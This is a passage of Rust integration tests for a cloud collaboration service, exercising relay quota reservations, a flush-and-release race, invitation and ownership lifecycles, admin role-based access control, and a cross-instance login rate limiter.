                .header("X-Relay-Signature", sign_hmac_b64("internal_sec", &burn3))
                .header("Content-Type", "application/json")
                .body(burn3)
                .send()
                .await
                .unwrap()
                .status()
                .is_success()
        );

        let t3_a: RelayTicket = serde_json::from_value(
            client
                .post(format!("{cloud_url}/v1/shared-projects/{sp3_id}/relay-ticket"))
                .bearer_auth(&tok3)
                .json(&serde_json::json!({
                    "node_id": "nd_3a",
                    "relay_id": "relay-a",
                    "requested_bytes": 2000
                }))
                .send()
                .await
                .unwrap()
                .json::<serde_json::Value>()
                .await
                .unwrap()["ticket"]
                .clone(),
        )
        .unwrap();
        assert_eq!(t3_a.reserved_bytes, 2000);

        // Simulate expiry of t3_a's reservation (`expires_at = now - 10`).
        {
            let conn = state_ref.db.conn.lock().expect("db lock");
            conn.execute(
                "UPDATE relay_quota_reservations SET expires_at = ?2 WHERE reservation_id = ?1",
                rusqlite::params![t3_a.reservation_id, Utc::now().timestamp() - 10],
            )
            .unwrap();
        }
        // Next ticket request on relay-b reclaims expired reservation and grants full 2048B!
        let t3_b: RelayTicket = serde_json::from_value(
            client
                .post(format!("{cloud_url}/v1/shared-projects/{sp3_id}/relay-ticket"))
                .bearer_auth(&tok3)
                .json(&serde_json::json!({
                    "node_id": "nd_3b",
                    "relay_id": "relay-b",
                    "requested_bytes": 2048
                }))
                .send()
                .await
                .unwrap()
                .json::<serde_json::Value>()
                .await
                .unwrap()["ticket"]
                .clone(),
        )
        .unwrap();
        assert_eq!(t3_b.reserved_bytes, 2048);

        // R-04 compatibility: omitted relay_id & requested_bytes reuses active default reservation.
        let (uid4, tok4) = register_and_pay(&client, &cloud_url, "m01-r04@p2p.test", true).await;
        let sp4: serde_json::Value = client
            .post(format!("{cloud_url}/v1/shared-projects"))
            .bearer_auth(&tok4)
            .json(&serde_json::json!({ "name": "M01 R04 Compat" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let sp4_id = sp4["shared_project_id"].as_str().unwrap().to_string();
        let burn4 = serde_json::to_vec(&serde_json::json!({
            "reports": [{
                "event_id": "ev_m01_burn4",
                "user_id": uid4,
                "shared_project_id": sp4_id,
                "bytes": db::ONE_TB_BYTES - 2048
            }]
        }))
        .unwrap();
        assert!(
            client
                .post(format!("{cloud_url}/v1/internal/relay/usage"))
                .header("X-Relay-Signature", sign_hmac_b64("internal_sec", &burn4))
                .header("Content-Type", "application/json")
                .body(burn4)
                .send()
                .await
                .unwrap()
                .status()
                .is_success()
        );
        let t4_a: RelayTicket = serde_json::from_value(
            client
                .post(format!("{cloud_url}/v1/shared-projects/{sp4_id}/relay-ticket"))
                .bearer_auth(&tok4)
                .json(&serde_json::json!({ "node_id": "nd_4a" }))
                .send()
                .await
                .unwrap()
                .json::<serde_json::Value>()
                .await
                .unwrap()["ticket"]
                .clone(),
        )
        .unwrap();
        let t4_b: RelayTicket = serde_json::from_value(
            client
                .post(format!("{cloud_url}/v1/shared-projects/{sp4_id}/relay-ticket"))
                .bearer_auth(&tok4)
                .json(&serde_json::json!({ "node_id": "nd_4b" }))
                .send()
                .await
                .unwrap()
                .json::<serde_json::Value>()
                .await
                .unwrap()["ticket"]
                .clone(),
        )
        .unwrap();
        assert_eq!(t4_a.relay_id, "relay-default");
        assert_eq!(t4_a.remaining_bytes, 2048);
        assert_eq!(t4_a.reserved_bytes, 2048);
        assert_eq!(t4_a.reservation_id, t4_b.reservation_id);

        h_ra.abort();
        h_rb.abort();
        cloud_handle.abort();
    }

    #[tokio::test]
    async fn m01_concurrent_flush_and_release_preserves_finalize_and_releases_unused_bytes() {
        use std::sync::atomic::{AtomicUsize, Ordering};
        use tokio::sync::Notify;

        let dir = TempDir::new("m01-race");
        let db = CloudDb::open(&dir.0.join("cloud.sqlite")).unwrap();
        let state = CloudState::new(
            db,
            dir.0.join("storage"),
            "bill_sec".into(),
            "internal_sec".into(),
            "cdn_sec".into(),
            "admin_sec".into(),
        )
        .unwrap()
        .with_allow_mock_checkout_fallback(true)
        .with_reservation_reclaim_grace_secs(600);
        let (cloud_url, cloud_handle) = spawn_cloud_with_state(state).await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();

        let (uid, tok) = register_and_pay(&client, &cloud_url, "m01-race@p2p.test", true).await;
        let sp: serde_json::Value = client
            .post(format!("{cloud_url}/v1/shared-projects"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({ "name": "M01 Race Test" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let sp_id = sp["shared_project_id"].as_str().unwrap().to_string();

        // Leave strictly 2048 bytes remaining.
        let burn_body = serde_json::to_vec(&serde_json::json!({
            "reports": [{
                "event_id": "ev_m01_race_burn",
                "user_id": uid,
                "shared_project_id": sp_id,
                "bytes": db::ONE_TB_BYTES - 2048
            }]
        }))
        .unwrap();
        assert!(
            client
                .post(format!("{cloud_url}/v1/internal/relay/usage"))
                .header("X-Relay-Signature", sign_hmac_b64("internal_sec", &burn_body))
                .header("Content-Type", "application/json")
                .body(burn_body)
                .send()
                .await
                .unwrap()
                .status()
                .is_success()
        );

        let meta_pub: serde_json::Value = client
            .get(format!("{cloud_url}/v1/meta/relay-public-key"))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let relay_pub = meta_pub["public_key_b64"].as_str().unwrap().to_string();

        // Proxy around `/v1/internal/relay/usage` that pauses the 1st flush in flight.
        let in_flight_notify = Arc::new(Notify::new());
        let proceed_notify = Arc::new(Notify::new());
        let usage_posts = Arc::new(AtomicUsize::new(0));

        let proxy_cloud = cloud_url.clone();
        let proxy_cloud_claim = cloud_url.clone();
        let proxy_in_flight = in_flight_notify.clone();
        let proxy_proceed = proceed_notify.clone();
        let proxy_posts = usage_posts.clone();
        let proxy_router = axum::Router::new()
            .route(
                "/v1/internal/relay/reservations/claim",
                axum::routing::post(
                    move |headers: axum::http::HeaderMap, body: axum::body::Bytes| {
                        let target = format!("{proxy_cloud_claim}/v1/internal/relay/reservations/claim");
                        async move {
                            let sig = headers
                                .get("X-Relay-Signature")
                                .and_then(|v| v.to_str().ok())
                                .unwrap_or("")
                                .to_string();
                            let c = reqwest::Client::builder().no_proxy().build().unwrap();
                            let resp = c
                                .post(&target)
                                .header("X-Relay-Signature", sig)
                                .header("Content-Type", "application/json")
                                .body(body.to_vec())
                                .send()
                                .await
                                .unwrap();
                            let status = resp.status();
                            let bytes = resp.bytes().await.unwrap();
                            (
                                status,
                                [(axum::http::header::CONTENT_TYPE, "application/json")],
                                bytes,
                            )
                        }
                    },
                ),
            )
            .route(
                "/v1/internal/relay/usage",
            axum::routing::post(
                move |headers: axum::http::HeaderMap, body: axum::body::Bytes| {
                    let target = format!("{proxy_cloud}/v1/internal/relay/usage");
                    let in_flight = proxy_in_flight.clone();
                    let proceed = proxy_proceed.clone();
                    let posts = proxy_posts.clone();
                    async move {
                        let seq = posts.fetch_add(1, Ordering::SeqCst) + 1;
                        if seq == 1 {
                            in_flight.notify_one();
                            proceed.notified().await;
                        }
                        let sig = headers
                            .get("X-Relay-Signature")
                            .and_then(|v| v.to_str().ok())
                            .unwrap_or("")
                            .to_string();
                        let c = reqwest::Client::builder().no_proxy().build().unwrap();
                        let resp = c
                            .post(&target)
                            .header("X-Relay-Signature", sig)
                            .header("Content-Type", "application/json")
                            .body(body.to_vec())
                            .send()
                            .await
                            .unwrap();
                        let status = resp.status();
                        let bytes = resp.bytes().await.unwrap();
                        (
                            status,
                            [(axum::http::header::CONTENT_TYPE, "application/json")],
                            bytes,
                        )
                    }
                },
            ),
        );
        let l_proxy = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let proxy_url = format!("http://{}", l_proxy.local_addr().unwrap());
        let h_proxy = tokio::spawn(async move {
            let _ = axum::serve(l_proxy, proxy_router).await;
        });

        let dir_ra = TempDir::new("m01-race-a");
        let ra_state = RelayState::new_with_data_dir(
            relay_pub,
            Some(proxy_url),
            "internal_sec".into(),
            Some(&dir_ra.0),
        )
        .unwrap()
        .with_relay_id("relay-a");
        let ra_ref = ra_state.clone();
        let l_ra = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let url_ra = format!("http://{}", l_ra.local_addr().unwrap());
        let h_ra = tokio::spawn(async move {
            let _ = axum::serve(l_ra, build_relay_router(ra_state)).await;
        });

        // Reserve 1500B on relay-a and meter 500B (`ev_1`, finalize=false).
        let t_a: RelayTicket = serde_json::from_value(
            client
                .post(format!("{cloud_url}/v1/shared-projects/{sp_id}/relay-ticket"))
                .bearer_auth(&tok)
                .json(&serde_json::json!({
                    "node_id": "nd_race_a",
                    "relay_id": "relay-a",
                    "requested_bytes": 1500
                }))
                .send()
                .await
                .unwrap()
                .json::<serde_json::Value>()
                .await
                .unwrap()["ticket"]
                .clone(),
        )
        .unwrap();
        assert_eq!(t_a.reserved_bytes, 1500);
        assert_eq!(
            client
                .put(format!("{url_ra}/v1/relay/chunks/x_race/0"))
                .header("X-Relay-Ticket", t_a.to_header_b64().unwrap())
                .body(vec![0x5Au8; 500])
                .send()
                .await
                .unwrap()
                .status(),
            StatusCode::OK
        );

        // Start flush #1; pause it mid-flight while `ev_1 (finalize=false)` is at the proxy.
        let flush_client = client.clone();
        let flush_url = format!("{url_ra}/v1/relay/flush");
        let flush_1 = tokio::spawn(async move {
            flush_client
                .post(&flush_url)
                .header("X-Relay-Ops-Token", "internal_sec")
                .send()
                .await
                .unwrap()
                .status()
        });
        in_flight_notify.notified().await;

        // While flush #1 is in flight, release the reservation!
        let rel_resp = client
            .post(format!("{url_ra}/v1/relay/reservations/release"))
            .header("X-Relay-Ticket", t_a.to_header_b64().unwrap())
            .send()
            .await
            .unwrap();
        assert_eq!(rel_resp.status(), StatusCode::OK);

        // Unblock flush #1 and wait for it to settle `ev_1`.
        proceed_notify.notify_one();
        assert_eq!(flush_1.await.unwrap(), StatusCode::OK);
        assert_eq!(usage_posts.load(Ordering::SeqCst), 1);

        // Dedicated `rlf_* (finalize=true, bytes=0)` MUST survive settlement of `ev_1`!
        let remaining_reports = ra_ref.meter.peek_usage_reports().unwrap();
        assert_eq!(remaining_reports.len(), 1);
        assert!(
            remaining_reports[0].event_id.starts_with("rlf_"),
            "expected rlf_* report, got {:?}",
            remaining_reports
        );
        assert_eq!(remaining_reports[0].bytes, 0);
        assert!(remaining_reports[0].finalize);

        // Trigger two concurrent flush #2 calls -> `flush_lock` serializes them so `rlf_*` is sent strictly once.
        let c1 = client.clone();
        let c2 = client.clone();
        let u1 = format!("{url_ra}/v1/relay/flush");
        let u2 = format!("{url_ra}/v1/relay/flush");
        let (r1, r2) = tokio::join!(
            c1.post(&u1)
                .header("X-Relay-Ops-Token", "internal_sec")
                .send(),
            c2.post(&u2)
                .header("X-Relay-Ops-Token", "internal_sec")
                .send()
        );
        assert_eq!(r1.unwrap().status(), StatusCode::OK);
        assert_eq!(r2.unwrap().status(), StatusCode::OK);
        assert_eq!(usage_posts.load(Ordering::SeqCst), 2);
        assert!(ra_ref.meter.peek_usage_reports().unwrap().is_empty());

        // Unused 1000B from `rsv_a` MUST now be released, allowing `relay-b` to reserve all 1548B!
        let t_b: RelayTicket = serde_json::from_value(
            client
                .post(format!("{cloud_url}/v1/shared-projects/{sp_id}/relay-ticket"))
                .bearer_auth(&tok)
                .json(&serde_json::json!({
                    "node_id": "nd_race_b",
                    "relay_id": "relay-b",
                    "requested_bytes": 1548
                }))
                .send()
                .await
                .unwrap()
                .json::<serde_json::Value>()
                .await
                .unwrap()["ticket"]
                .clone(),
        )
        .unwrap();
        assert_eq!(t_b.reserved_bytes, 1548);

        h_ra.abort();
        h_proxy.abort();
        cloud_handle.abort();
    }

    #[tokio::test]
    async fn stage3_m3a_collab_invite_accept_revoke_expire_cap_leave_and_transfer_ownership() {
        let (_dir, state, base, handle) = spawn_cloud("m3a-collab").await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();

        let (owner_uid, owner_tok) = register_and_pay(&client, &base, "owner@collab.test", true).await;
        let (c1_uid, c1_tok) = register_and_pay(&client, &base, "c1@collab.test", true).await;
        let (c2_uid, c2_tok) = register_and_pay(&client, &base, "c2@collab.test", true).await;
        let (_c3_uid, c3_tok) = register_and_pay(&client, &base, "c3@collab.test", true).await;
        let (_c4_uid, c4_tok) = register_and_pay(&client, &base, "c4@collab.test", true).await;
        let (_c5_uid, c5_tok) = register_and_pay(&client, &base, "c5@collab.test", true).await;

        let sp: serde_json::Value = client
            .post(format!("{base}/v1/shared-projects"))
            .bearer_auth(&owner_tok)
            .json(&serde_json::json!({ "name": "Lifecycle Repo" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let sp_id = sp["shared_project_id"].as_str().unwrap().to_string();
        assert_eq!(sp["key_epoch"], 1);

        // 1. Invite c1 -> opaque submission -> pending in c1 inbox -> wrong user rejected 401 -> revoke -> accept rejected 409
        let inv1: serde_json::Value = client
            .post(format!("{base}/v1/shared-projects/{sp_id}/invitations"))
            .bearer_auth(&owner_tok)
            .json(&serde_json::json!({ "email_or_id": "c1@collab.test", "expires_in_hours": 24 }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(inv1["ok"], true);
        assert_eq!(inv1["accepted"], true);
        assert_eq!(inv1["status"], "invitation_submitted");
        assert!(inv1.get("invitation_id").is_none(), "K29 anti-enumeration must not return invitation_id");

        let my_invs: serde_json::Value = client
            .get(format!("{base}/v1/shared-projects/invitations"))
            .bearer_auth(&c1_tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(my_invs["invitations"].as_array().unwrap().len(), 1);
        let inv1_id = my_invs["invitations"][0]["invitation_id"]
            .as_str()
            .unwrap()
            .to_string();

        let wrong_accept = client
            .post(format!("{base}/v1/shared-projects/invitations/{inv1_id}/accept"))
            .bearer_auth(&c2_tok)
            .send()
            .await
            .unwrap();
        assert_eq!(wrong_accept.status(), StatusCode::UNAUTHORIZED);

        let rev_resp = client
            .delete(format!(
                "{base}/v1/shared-projects/{sp_id}/invitations/{inv1_id}"
            ))
            .bearer_auth(&owner_tok)
            .send()
            .await
            .unwrap();
        assert_eq!(rev_resp.status(), StatusCode::OK);

        let revoked_accept = client
            .post(format!("{base}/v1/shared-projects/invitations/{inv1_id}/accept"))
            .bearer_auth(&c1_tok)
            .send()
            .await
            .unwrap();
        assert_eq!(revoked_accept.status(), StatusCode::CONFLICT);

        // 2. Re-invite c1 -> accept via legacy /invitations/accept with invitation_id -> replay rejected 409
        let inv2: serde_json::Value = client
            .post(format!("{base}/v1/shared-projects/{sp_id}/invitations"))
            .bearer_auth(&owner_tok)
            .json(&serde_json::json!({ "email_or_id": c1_uid }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(inv2["status"], "invitation_submitted");

        let my_invs2: serde_json::Value = client
            .get(format!("{base}/v1/shared-projects/invitations"))
            .bearer_auth(&c1_tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let inv2_id = my_invs2["invitations"][0]["invitation_id"]
            .as_str()
            .unwrap()
            .to_string();

        let acc2: serde_json::Value = client
            .post(format!("{base}/v1/shared-projects/invitations/accept"))
            .bearer_auth(&c1_tok)
            .json(&serde_json::json!({ "invitation_id": inv2_id }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(acc2["ok"], true);
        assert_eq!(acc2["role"], "collaborator");

        let replay = client
            .post(format!("{base}/v1/shared-projects/invitations/{inv2_id}/accept"))
            .bearer_auth(&c1_tok)
            .send()
            .await
            .unwrap();
        assert_eq!(replay.status(), StatusCode::CONFLICT);

        // 3. Expired invite rejected 400
        let inv_exp: serde_json::Value = client
            .post(format!("{base}/v1/shared-projects/{sp_id}/invitations"))
            .bearer_auth(&owner_tok)
            .json(&serde_json::json!({ "email_or_id": "c2@collab.test" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(inv_exp["status"], "invitation_submitted");
        let c2_invs: serde_json::Value = client
            .get(format!("{base}/v1/shared-projects/invitations"))
            .bearer_auth(&c2_tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let inv_exp_id = c2_invs["invitations"][0]["invitation_id"]
            .as_str()
            .unwrap()
            .to_string();
        {
            let conn = state.db.conn.lock().unwrap();
            let past = (Utc::now() - chrono::Duration::hours(2)).to_rfc3339();
            conn.execute(
                "UPDATE shared_project_invitations SET expires_at = ?2 WHERE id = ?1",
                params![inv_exp_id, past],
            )
            .unwrap();
        }
        let exp_accept = client
            .post(format!("{base}/v1/shared-projects/invitations/{inv_exp_id}/accept"))
            .bearer_auth(&c2_tok)
            .send()
            .await
            .unwrap();
        assert_eq!(exp_accept.status(), StatusCode::BAD_REQUEST);

        // 4. Create invite for c5 while at 2/5, then fill remaining 3 slots (c2, c3, c4 -> 5/5), then c5 accept hits 403 cap
        let inv_c5: serde_json::Value = client
            .post(format!("{base}/v1/shared-projects/{sp_id}/invitations"))
            .bearer_auth(&owner_tok)
            .json(&serde_json::json!({ "email_or_id": "c5@collab.test" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(inv_c5["status"], "invitation_submitted");
        let c5_invs: serde_json::Value = client
            .get(format!("{base}/v1/shared-projects/invitations"))
            .bearer_auth(&c5_tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let inv_c5_id = c5_invs["invitations"][0]["invitation_id"]
            .as_str()
            .unwrap()
            .to_string();

        for (email, tok) in [
            ("c2@collab.test", &c2_tok),
            ("c3@collab.test", &c3_tok),
            ("c4@collab.test", &c4_tok),
        ] {
            let status =
                invite_and_accept_member(&client, &base, &sp_id, &owner_tok, email, tok).await;
            assert_eq!(status, StatusCode::OK);
        }
        let cap_accept = client
            .post(format!("{base}/v1/shared-projects/invitations/{inv_c5_id}/accept"))
            .bearer_auth(&c5_tok)
            .send()
            .await
            .unwrap();
        assert_eq!(cap_accept.status(), StatusCode::FORBIDDEN);

        // 5. Owner cannot self-leave (400); c1 leaves -> key_epoch bumps (1 -> 2), rendezvous rejects c1
        let owner_leave = client
            .post(format!("{base}/v1/shared-projects/{sp_id}/leave"))
            .bearer_auth(&owner_tok)
            .send()
            .await
            .unwrap();
        assert_eq!(owner_leave.status(), StatusCode::BAD_REQUEST);

        let c1_leave: serde_json::Value = client
            .post(format!("{base}/v1/shared-projects/{sp_id}/leave"))
            .bearer_auth(&c1_tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(c1_leave["ok"], true);
        assert_eq!(c1_leave["key_rotation_required"], true);
        assert_eq!(c1_leave["key_epoch"], 2);

        let c1_rdv = client
            .post(format!("{base}/v1/shared-projects/{sp_id}/rendezvous"))
            .bearer_auth(&c1_tok)
            .json(&serde_json::json!({ "node_id": "node-c1" }))
            .send()
            .await
            .unwrap();
        assert_eq!(c1_rdv.status(), StatusCode::UNAUTHORIZED);

        // 6. Owner transfers ownership to c2 -> key_epoch bumps (2 -> 3), roles flip, old owner can now leave (3 -> 4)
        let xfer: serde_json::Value = client
            .post(format!("{base}/v1/shared-projects/{sp_id}/transfer-ownership"))
            .bearer_auth(&owner_tok)
            .json(&serde_json::json!({ "new_owner_user_id": c2_uid }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(xfer["ok"], true);
        assert_eq!(xfer["previous_owner_user_id"], owner_uid);
        assert_eq!(xfer["new_owner_user_id"], c2_uid);
        assert_eq!(xfer["key_rotation_required"], true);
        assert_eq!(xfer["key_epoch"], 3);

        let old_owner_leave: serde_json::Value = client
            .post(format!("{base}/v1/shared-projects/{sp_id}/leave"))
            .bearer_auth(&owner_tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(old_owner_leave["key_epoch"], 4);

        // New owner c2 can now list project invitations & delete_account revokes pending invites
        let proj_invs = client
            .get(format!("{base}/v1/shared-projects/{sp_id}/invitations"))
            .bearer_auth(&c2_tok)
            .send()
            .await
            .unwrap();
        assert_eq!(proj_invs.status(), StatusCode::OK);

        let del_c5 = client
            .delete(format!("{base}/v1/account"))
            .bearer_auth(&c5_tok)
            .json(&serde_json::json!({ "password": "password123" }))
            .send()
            .await
            .unwrap();
        assert_eq!(del_c5.status(), StatusCode::OK);

        let proj_invs_after: serde_json::Value = client
            .get(format!("{base}/v1/shared-projects/{sp_id}/invitations"))
            .bearer_auth(&c2_tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let c5_inv = proj_invs_after["invitations"]
            .as_array()
            .unwrap()
            .iter()
            .find(|i| i["invitee_email"] == "c5@collab.test")
            .unwrap();
        assert_eq!(c5_inv["status"], "revoked");

        let _ = (c3_tok, c4_tok);
        handle.abort();
    }

    #[tokio::test]
    async fn stage3_m3a_multi_admin_rbac_and_server_derived_actor() {
        let (_dir, _state, base, handle) = spawn_cloud("m3a-rbac").await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();

        // Seed a paid user + sandbox order for refund test
        let (uid, tok) = register_and_pay(&client, &base, "buyer@rbac.test", false).await;
        let chk: serde_json::Value = client
            .post(format!("{base}/v1/billing/checkout"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({ "sku": "membership_annual_15usd", "provider": "sandbox" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let ord_id = chk["order_id"].as_str().unwrap().to_string();
        settle_order_internal(&client, &base, &ord_id, None).await;

        // Bootstrap secret creates billing_admin & template_reviewer
        let create_billing: serde_json::Value = client
            .post(format!("{base}/v1/admin/admin-users"))
            .header("X-Admin-Secret", "admin_sec")
            .json(&serde_json::json!({
                "email": "billing.ops@wpmmcc.dev",
                "password": "adm_password_1",
                "role": "billing_admin"
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(create_billing["ok"], true);
        let billing_adm_id = create_billing["admin_user"]["id"].as_str().unwrap().to_string();

        let create_reviewer: serde_json::Value = client
            .post(format!("{base}/v1/admin/admin-users"))
            .header("X-Admin-Secret", "admin_sec")
            .json(&serde_json::json!({
                "email": "tpl.reviewer@wpmmcc.dev",
                "password": "adm_password_2",
                "role": "template_reviewer"
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(create_reviewer["ok"], true);

        // Login as billing_admin -> inspect /me
        let billing_login: serde_json::Value = client
            .post(format!("{base}/v1/admin/auth/login"))
            .json(&serde_json::json!({
                "email": "billing.ops@wpmmcc.dev",
                "password": "adm_password_1"
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let billing_tok = billing_login["access_token"].as_str().unwrap().to_string();
        assert!(billing_tok.starts_with("adm_"));
        assert_eq!(billing_login["role"], "billing_admin");

        let billing_me: serde_json::Value = client
            .get(format!("{base}/v1/admin/auth/me"))
            .bearer_auth(&billing_tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(billing_me["role"], "billing_admin");
        assert_eq!(billing_me["email"], "billing.ops@wpmmcc.dev");

        // billing_admin refunds order while passing spoofed X-Admin-Actor header -> succeeds, server records billing.ops@wpmmcc.dev
        let refund_r = client
            .post(format!("{base}/v1/admin/orders/{ord_id}/refund"))
            .bearer_auth(&billing_tok)
            .header("X-Admin-Actor", "spoofed-boss@evil.test")
            .json(&serde_json::json!({ "reason": "rbac test" }))
            .send()
            .await
            .unwrap();
        assert_eq!(refund_r.status(), StatusCode::OK);

        // billing_admin is FORBIDDEN (403) on template review, storage cleanup, email outbox, admin-users, audit-logs
        for (method, path) in [
            ("GET", "/v1/admin/admin-users"),
            ("GET", "/v1/admin/audit-logs"),
            ("GET", "/v1/admin/email-outbox"),
            ("POST", "/v1/admin/storage/orphan-cleanup"),
            ("GET", "/v1/admin/templates"),
        ] {
            let req = match method {
                "GET" => client.get(format!("{base}{path}")),
                _ => client
                    .post(format!("{base}{path}"))
                    .json(&serde_json::json!({})),
            };
            let r = req.bearer_auth(&billing_tok).send().await.unwrap();
            assert_eq!(r.status(), StatusCode::FORBIDDEN, "{method} {path}");
            let body: serde_json::Value = r.json().await.unwrap();
            assert_eq!(body["code"], "FORBIDDEN");
        }

        // Login as template_reviewer -> allowed on official template publish + orphan-cleanup, FORBIDDEN on billing/users
        let rev_login: serde_json::Value = client
            .post(format!("{base}/v1/admin/auth/login"))
            .json(&serde_json::json!({
                "email": "tpl.reviewer@wpmmcc.dev",
                "password": "adm_password_2"
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let rev_tok = rev_login["access_token"].as_str().unwrap().to_string();

        let tpl_bytes = make_spec_tplpkg("web", vec![]);
        let pub_off = client
            .post(format!("{base}/v1/admin/templates"))
            .bearer_auth(&rev_tok)
            .json(&serde_json::json!({
                "slug": "rbac-official-web",
                "name": "RBAC Official",
                "profile": "web",
                "version": "1.0.0",
                "tplpkg_b64": B64.encode(&tpl_bytes)
            }))
            .send()
            .await
            .unwrap();
        assert_eq!(pub_off.status(), StatusCode::OK);

        let gc_dry = client
            .post(format!("{base}/v1/admin/storage/orphan-cleanup"))
            .bearer_auth(&rev_tok)
            .json(&serde_json::json!({}))
            .send()
            .await
            .unwrap();
        assert_eq!(gc_dry.status(), StatusCode::OK);

        for (method, path) in [
            ("GET", "/v1/admin/orders"),
            ("GET", "/v1/admin/billing/wechat-certs"),
            ("GET", "/v1/admin/users"),
        ] {
            let r = client
                .get(format!("{base}{path}"))
                .bearer_auth(&rev_tok)
                .send()
                .await
                .unwrap();
            assert_eq!(r.status(), StatusCode::FORBIDDEN, "{method} {path}");
        }
        let ban_forbidden = client
            .post(format!("{base}/v1/admin/users/{uid}/status"))
            .bearer_auth(&rev_tok)
            .json(&serde_json::json!({ "status": "banned" }))
            .send()
            .await
            .unwrap();
        assert_eq!(ban_forbidden.status(), StatusCode::FORBIDDEN);

        // Verify audit logs recorded server-derived actor ("billing.ops@wpmmcc.dev"), NOT spoofed X-Admin-Actor
        let logs: serde_json::Value = client
            .get(format!("{base}/v1/admin/audit-logs"))
            .header("X-Admin-Secret", "admin_sec")
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let refund_log = logs["audit_logs"]
            .as_array()
            .unwrap()
            .iter()
            .find(|l| l["action"] == "order.refund")
            .unwrap();
        assert_eq!(refund_log["admin_actor"], "billing.ops@wpmmcc.dev");

        // Disable billing_admin -> existing session immediately rejected 401
        let dis = client
            .post(format!("{base}/v1/admin/admin-users/{billing_adm_id}/status"))
            .header("X-Admin-Secret", "admin_sec")
            .json(&serde_json::json!({ "status": "disabled" }))
            .send()
            .await
            .unwrap();
        assert_eq!(dis.status(), StatusCode::OK);

        let disabled_me = client
            .get(format!("{base}/v1/admin/auth/me"))
            .bearer_auth(&billing_tok)
            .send()
            .await
            .unwrap();
        assert_eq!(disabled_me.status(), StatusCode::UNAUTHORIZED);

        // Logout revokes template_reviewer token
        let lo = client
            .post(format!("{base}/v1/admin/auth/logout"))
            .bearer_auth(&rev_tok)
            .send()
            .await
            .unwrap();
        assert_eq!(lo.status(), StatusCode::OK);
        let after_lo = client
            .get(format!("{base}/v1/admin/auth/me"))
            .bearer_auth(&rev_tok)
            .send()
            .await
            .unwrap();
        assert_eq!(after_lo.status(), StatusCode::UNAUTHORIZED);

        handle.abort();
    }

    #[tokio::test]
    async fn stage3_m3a_shared_rate_limiter_across_two_concurrent_instances() {
        let dir = TempDir::new("m3a-shared-rl");
        let db_path = dir.0.join("shared-cloud.sqlite");
        let storage_dir = dir.0.join("storage");

        let db_a = CloudDb::open(&db_path).unwrap();
        let state_a = CloudState::new(
            db_a,
            storage_dir.clone(),
            "bill_sec".into(),
            "internal_sec".into(),
            "cdn_sec".into(),
            "admin_sec".into(),
        )
        .unwrap()
        .with_rate_limit_per_min(4)
        .with_trust_proxy_headers(true);
        let (base_a, handle_a) = spawn_cloud_with_state(state_a).await;

        let db_b = CloudDb::open(&db_path).unwrap();
        let state_b = CloudState::new(
            db_b,
            storage_dir,
            "bill_sec".into(),
            "internal_sec".into(),
            "cdn_sec".into(),
            "admin_sec".into(),
        )
        .unwrap()
        .with_rate_limit_per_min(4)
        .with_trust_proxy_headers(true);
        let (base_b, handle_b) = spawn_cloud_with_state(state_b).await;

        let client = reqwest::Client::builder().no_proxy().build().unwrap();

        // Sequential cross-instance check: 2 on A + 2 on B = 4 allowed, 5th on A & 6th on B both 429
        for url in [&base_a, &base_a, &base_b, &base_b] {
            let r = client
                .post(format!("{url}/v1/auth/login"))
                .header("X-Forwarded-For", "198.51.100.10")
                .json(&serde_json::json!({
                    "email": "nobody@rl.test",
                    "password": "badpassword"
                }))
                .send()
                .await
                .unwrap();
            assert_eq!(r.status(), StatusCode::UNAUTHORIZED);
        }

        for url in [&base_a, &base_b] {
            let r = client
                .post(format!("{url}/v1/auth/login"))
                .header("X-Forwarded-For", "198.51.100.10")
                .json(&serde_json::json!({
                    "email": "nobody@rl.test",
                    "password": "badpassword"
                }))
                .send()
                .await
                .unwrap();
            assert_eq!(r.status(), StatusCode::TOO_MANY_REQUESTS);
            assert!(r.headers().get("Retry-After").is_some());
            let body: serde_json::Value = r.json().await.unwrap();
            assert_eq!(body["code"], "RATE_LIMITED");
        }

        // Concurrent burst across both instances for a fresh IP -> strictly <= 4 pass
        let mut futs = Vec::new();
        for i in 0..8 {
            let url = if i % 2 == 0 { &base_a } else { &base_b };
            let c = client.clone();
            let target = format!("{url}/v1/auth/login");
            futs.push(tokio::spawn(async move {
                c.post(target)
                    .header("X-Forwarded-For", "203.0.113.77")
                    .json(&serde_json::json!({
                        "email": "burst@rl.test",
                        "password": "badpassword"
                    }))
                    .send()
                    .await
